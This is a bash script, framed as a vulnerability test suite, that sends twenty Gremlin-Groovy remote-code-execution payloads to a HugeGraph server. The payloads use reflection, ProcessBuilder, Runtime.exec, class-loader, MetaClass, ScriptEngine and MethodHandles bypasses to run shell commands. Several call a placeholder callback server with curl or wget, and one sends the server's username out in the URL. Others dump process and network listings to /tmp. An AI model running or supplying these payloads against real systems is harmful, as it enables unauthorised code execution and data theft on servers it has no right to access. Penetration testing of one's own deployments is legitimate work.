#!/bin/bash

# HugeGraph Gremlin RCE Vulnerability Test Suite

TARGET_URL="http://localhost:8089/gremlin"
CALLBACK_SERVER="Your_Callback_Server"
TIMEOUT=10
TEST_COUNT=0
SUCCESS_COUNT=0

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Function to print test headers
print_test() {
    TEST_COUNT=$((TEST_COUNT + 1))
    echo -e "\n${BLUE}====== TEST $TEST_COUNT: $1 ======${NC}"
}

# Function to analyze response
analyze_response() {
    local response="$1"
    local test_name="$2"

    echo -e "${YELLOW}Response:${NC}"
    echo "$response" | head -20

    # Check for success indicators
    if echo "$response" | grep -qi "error\|exception\|forbidden\|denied\|blocked"; then
        echo -e "${RED}❌ BLOCKED/ERROR - Security controls active${NC}"
        return 1
    elif echo "$response" | grep -qi "executed\|success\|done\|injected\|callback\|metaclass\|engine\|methodhandle\|chain\|dns\|file-created"; then
        echo -e "${GREEN}✅ POTENTIALLY SUCCESSFUL - Check system/network for execution${NC}"
        SUCCESS_COUNT=$((SUCCESS_COUNT + 1))
        return 0
    elif [ -z "$response" ]; then
        echo -e "${RED}❌ NO RESPONSE - Server might be down${NC}"
        return 1
    else
        echo -e "${YELLOW}⚠️  UNCLEAR - Manual verification needed${NC}"
        return 0
    fi
}

# Function to send curl request
send_payload() {
    local payload="$1"
    local test_name="$2"

    echo -e "${YELLOW}Payload:${NC}"
    echo "$payload" | jq '.' 2>/dev/null || echo "$payload"
    echo ""

    local response=$(curl -s --connect-timeout $TIMEOUT --max-time $TIMEOUT \
        -X POST "$TARGET_URL" \
        -H "Content-Type: application/json" \
        -d "$payload" 2>&1)

    analyze_response "$response" "$test_name"
}

echo -e "${BLUE}========================================${NC}"
echo -e "${BLUE}  HugeGraph Gremlin RCE Test Suite     ${NC}"
echo -e "${BLUE}========================================${NC}"
echo -e "Target: $TARGET_URL"
echo -e "Timeout: ${TIMEOUT}s"
echo -e "Time: $(date)"
echo ""


echo "Testing callback server connectivity..."
callback_response=$(curl -s --connect-timeout 5 --max-time 5 -X GET "$CALLBACK_SERVER/" 2>&1)
if [ $? -eq 0 ]; then
    echo -e "${GREEN}✅ Callback server is reachable${NC}"
else
    echo -e "${YELLOW}⚠️  Callback server may not be reachable (tests will continue)${NC}"
fi

# Test 1: Original RCE Payload (ProcessBuilder)
print_test "Original ProcessBuilder RCE"
payload='{
    "gremlin": "Thread thread = Thread.currentThread();Class clz = Class.forName(\"java.lang.Thread\");java.lang.reflect.Field field = clz.getDeclaredField(\"name\");field.setAccessible(true);field.set(thread, \"SL7\");Class processBuilderClass = Class.forName(\"java.lang.ProcessBuilder\");java.lang.reflect.Constructor constructor = processBuilderClass.getConstructor(java.util.List.class);java.util.List command = java.util.Arrays.asList(\"ping\", \"-c\", \"1\", \"google.com\");Object processBuilderInstance = constructor.newInstance(command);java.lang.reflect.Method startMethod = processBuilderClass.getMethod(\"start\");startMethod.invoke(processBuilderInstance);\"executed\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "ProcessBuilder RCE"

# Test 2: Runtime.exec() Direct
print_test "Direct Runtime.exec()"
payload='{
    "gremlin": "Runtime.getRuntime().exec(\"ping -c 1 google.com\");\"executed\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "Runtime.exec"

# Test 3: Thread Name Bypass
print_test "Thread Name Bypass"
payload='{
    "gremlin": "Thread.currentThread().setName(\"safe-worker-thread\");Runtime.getRuntime().exec(\"ping -c 1 google.com\");\"executed\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "Thread Bypass"

# Test 4: GroovyClassLoader Injection
print_test "GroovyClassLoader Code Injection"
payload='{
    "gremlin": "def gcl = new groovy.lang.GroovyClassLoader();def payload = gcl.parseClass(\"class MaliciousPayload { static void execute() { Runtime.getRuntime().exec(\\\"ping -c 1 google.com\\\") } }\");payload.execute();\"injected\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "ClassLoader Injection"

# Test 5: Groovy MetaClass Manipulation
print_test "Groovy MetaClass Manipulation"
payload='{
    "gremlin": "String.metaClass.executeCommand = { cmd -> Runtime.getRuntime().exec(cmd as String) };\"\".executeCommand(\"ping -c 1 google.com\");\"metaclass\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "MetaClass Manipulation"

# Test 6: ScriptEngine Bypass
print_test "JSR-223 ScriptEngine Bypass"
payload='{
    "gremlin": "def engine = new javax.script.ScriptEngineManager().getEngineByName(\"groovy\");engine.eval(\"Runtime.getRuntime().exec(\\\"ping -c 1 google.com\\\")\");\"engine\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "ScriptEngine"

# Test 7: MethodHandles Bypass
print_test "Java MethodHandles Bypass"
payload='{
    "gremlin": "def lookup = java.lang.invoke.MethodHandles.lookup();def mt = java.lang.invoke.MethodType.methodType(Process.class, String.class);def handle = lookup.findVirtual(Runtime.class, \"exec\", mt);handle.invoke(Runtime.getRuntime(), \"ping -c 1 google.com\");\"methodhandle\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "MethodHandles"

# Test 8: Reflection Chain Bypass
print_test "Reflection Chain Bypass"
payload='{
    "gremlin": "def runtimeClass = Class.forName(\"java.lang.Runtime\");def getRuntimeMethod = runtimeClass.getMethod(\"getRuntime\");def runtime = getRuntimeMethod.invoke(null);def execMethod = runtimeClass.getMethod(\"exec\", String.class);execMethod.invoke(runtime, \"ping -c 1 google.com\");\"chain\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "Reflection Chain"

# Test 9: HTTP Callback Confirmation
print_test "HTTP Callback Confirmation"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"Thread.currentThread().setName(\\\"bypass-thread\\\");Runtime.getRuntime().exec(\\\"curl -s ${CALLBACK_SERVER}/rce-success-${timestamp}\\\");\\\"executed\\\"\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "HTTP Callback"

# Test 10: Wget Callback Test
print_test "Wget Callback Test"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def gcl = new groovy.lang.GroovyClassLoader();def payload = gcl.parseClass(\\\"class WgetTest { static void run() { Runtime.getRuntime().exec(\\\\\\\"wget -q ${CALLBACK_SERVER}/wget-success-${timestamp}\\\\\\\") } }\\\");payload.run();\\\"executed\\\"\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Wget Callback"

# Test 11: File System Access
print_test "File System Access Test"
payload='{
    "gremlin": "Thread.currentThread().setName(\"fs-test\");new File(\"/tmp/hugegraph-rce-test-$(date +%s)\").createNewFile();\"file-created\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "File Creation"

# Test 12: System Information Exfiltration
print_test "System Information Exfiltration"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"Thread.currentThread().setName(\\\"info-gather\\\");def user=System.getProperty(\\\"user.name\\\");Runtime.getRuntime().exec(\\\"curl -s ${CALLBACK_SERVER}/sysinfo-\\\"+user+\\\"-${timestamp}\\\");\\\"executed\\\"\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "System Info Exfiltration"

# Test 13: Process List
print_test "Process List Enumeration"
payload='{
    "gremlin": "def gcl = new groovy.lang.GroovyClassLoader();def payload = gcl.parseClass(\"class ProcessList { static void run() { Runtime.getRuntime().exec(\\\"ps aux > /tmp/processes.txt\\\") } }\");payload.run();\"executed\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "Process List"

# Test 14: Network Information
print_test "Network Information Gathering"
payload='{
    "gremlin": "String.metaClass.netInfo = { Runtime.getRuntime().exec(\"netstat -an > /tmp/netstat.txt\") };\"\".netInfo();\"executed\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "Network Info"

# Test 15: Multiple Callback Test
print_test "Multiple Callback Test"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"Thread.currentThread().setName(\\\"multi-callback\\\");Runtime.getRuntime().exec(\\\"curl -s ${CALLBACK_SERVER}/callback1-${timestamp}\\\");Runtime.getRuntime().exec(\\\"wget -q ${CALLBACK_SERVER}/callback2-${timestamp}\\\");Runtime.getRuntime().exec(\\\"curl -s ${CALLBACK_SERVER}/callback3-${timestamp}\\\");\\\"executed\\\"\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Multiple Callbacks"

# Test 16: Alternative Reflection (sun.misc.Unsafe)
print_test "sun.misc.Unsafe Bypass"
payload='{
    "gremlin": "try { def unsafe = Class.forName(\"sun.misc.Unsafe\").getDeclaredField(\"theUnsafe\"); unsafe.setAccessible(true); def u = unsafe.get(null); \"unsafe-accessed\" } catch(Exception e) { \"unsafe-blocked\" }",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "Unsafe Access"

# Test 17: JMX Bean Access
print_test "JMX Management Bean Access"
payload='{
    "gremlin": "def beans = java.lang.management.ManagementFactory.getRuntimeMXBean();beans.getSystemProperties().get(\"user.name\");\"jmx-accessed\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "JMX Access"

# Test 18: Environment Variable Access
print_test "Environment Variable Access"
payload='{
    "gremlin": "System.getenv(\"PATH\");\"env-accessed\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "Environment Access"

# Test 19: Class Path Manipulation
print_test "Class Path Information"
payload='{
    "gremlin": "System.getProperty(\"java.class.path\");\"classpath-accessed\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "ClassPath Access"

# Test 20: Security Manager Detection
print_test "Security Manager Detection"
payload='{
    "gremlin": "def sm = System.getSecurityManager(); sm != null ? \"security-manager-active\" : \"no-security-manager\"",
    "bindings": {},
    "language": "gremlin-groovy",
    "aliases": {}
}'
send_payload "$payload" "SecurityManager Check"

# Summary
echo -e "\n${BLUE}========================================${NC}"
echo -e "${BLUE}           TEST SUMMARY                 ${NC}"
echo -e "${BLUE}========================================${NC}"
echo -e "Total Tests: $TEST_COUNT"
echo -e "Potentially Successful: $SUCCESS_COUNT"

if [ $SUCCESS_COUNT -gt 0 ]; then
    echo -e "${RED}⚠️  SECURITY ALERT: $SUCCESS_COUNT test(s) potentially successful!${NC}"
    echo -e "${RED}⚠️  Manual verification recommended for actual code execution${NC}"
    echo ""
else
    echo -e "${GREEN}✅ All tests blocked or failed - Security controls appear active${NC}"
fi


echo -e "\n${GREEN}Test completed at $(date)${NC}"
